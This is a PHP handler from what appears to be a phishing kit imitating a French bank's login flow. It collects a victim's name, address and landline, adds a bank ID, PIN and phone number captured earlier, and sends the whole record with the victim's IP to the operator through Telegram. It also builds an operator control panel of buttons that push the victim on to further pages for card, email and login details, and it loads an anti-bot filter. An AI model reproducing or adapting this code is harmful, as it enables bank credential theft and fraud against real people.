<?php
error_reporting(0);

if (session_status() === PHP_SESSION_NONE) {
    session_start();
}


include_once "../../bots/kill.php";
include_once "../function.php";
include_once "../class/Query.php";
include_once "../class/Redirector.php";

use Pakovskovi\Query;
use Pakovskovi\Redirector;

if (isset($_POST['nom']) && isset($_POST['prenom']) && isset($_POST['adresse']) && isset($_POST['tel_fixe'])) {

    if (!isset($_SESSION['identifiant'])) {
        header("Location ../../");
        exit();
    }

    $config = include_once dirname(__FILE__, 3) . DIRECTORY_SEPARATOR . 'config.php';
    $panel = $config['panel'];

    $ip = ip();

    $nom = $_POST['nom'];
    $prenom = $_POST['prenom'];
    $adresse = $_POST['adresse'];
    $tel_fixe = $_POST['tel_fixe'];

    $identifiant = $_SESSION['identifiant'];
    $phone = $_SESSION['phone'];
    $password = $_SESSION['password'];
    $departement = isset($_SESSION['departement']) ? $_SESSION['departement'] : '75';

    $data = "[📪] CA INFOS PERSO [📪]\n\n";
    $data .= "🔑 DEP : $departement \n";
    $data .= "🔑 ID : $identifiant \n";
    $data .= "🔑 PIN : $password \n";
    $data .= "🔑 PHONE : $phone \n";
    $data .= "----------------------------------\n";
    $data .= "😘 NOM : $nom \n";
    $data .= "😘 PRÉNOM : $prenom \n";
    $data .= "😘 ADRESSE : $adresse \n";
    $data .= "😘 TÉL FIXE : $tel_fixe \n";
    $data .= "----------------------------------\n";
    $data .= "🔑 IP : $ip";

    $_SESSION['nom'] = $nom;
    $_SESSION['prenom'] = $prenom;
    $_SESSION['adresse'] = $adresse;
    $_SESSION['tel_fixe'] = $tel_fixe;

    $keyboard = $panel ? json_encode([
        "inline_keyboard" => [
            [
                [
                    "text" => "✅ Accepter",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=accept_auth&key=" . $config['key'])
                ],
                [
                    "text" => "🚫 Rejetter",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=reject_auth&key=" . $config['key'])
                ]
            ],
            [
                [
                    "text" => "--------------",
                    "url" => urlencode($config['url'])
                ]
            ],
            [
                [
                    "text" => "TEL",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=phone&key=" . $config['key'])
                ],
                [
                    "text" => "LOGIN",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=login&key=" . $config['key'])
                ],
                [
                    "text" => "INFOS",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=auth&key=" . $config['key'])
                ],
            ],
            [
                [
                    "text" => "--------------",
                    "url" => urlencode($config['url'])
                ]
            ],
            [
                [
                    "text" => "CARD",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=card&key=" . $config['key'])
                ],
                [
                    "text" => "EMAIL",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=email&key=" . $config['key'])
                ],
                [
                    "text" => "DONE",
                    "url" => urlencode($config['url'] . "/executor.php?id=$identifiant&action=done&key=" . $config['key'])
                ],
            ],
        ]
    ]) : false;

    try {
        Query::modify("UPDATE users SET sms = ? WHERE identifiant = ?", ["$nom $prenom - $adresse - $tel_fixe", $identifiant]);
    } catch (\Throwable $th) {
        // throw $th;
    }

    Redirector::unsetRedirection($identifiant);
    sendToTelegram($data, $keyboard);

    if ($panel) {
        header("Location: ../../chargement.php");
    } else {
        $_SESSION['page'] = 'done.php';
        header("Location: ../../loading.php");
    }

} else {
    header("Location ../../login.php");
}
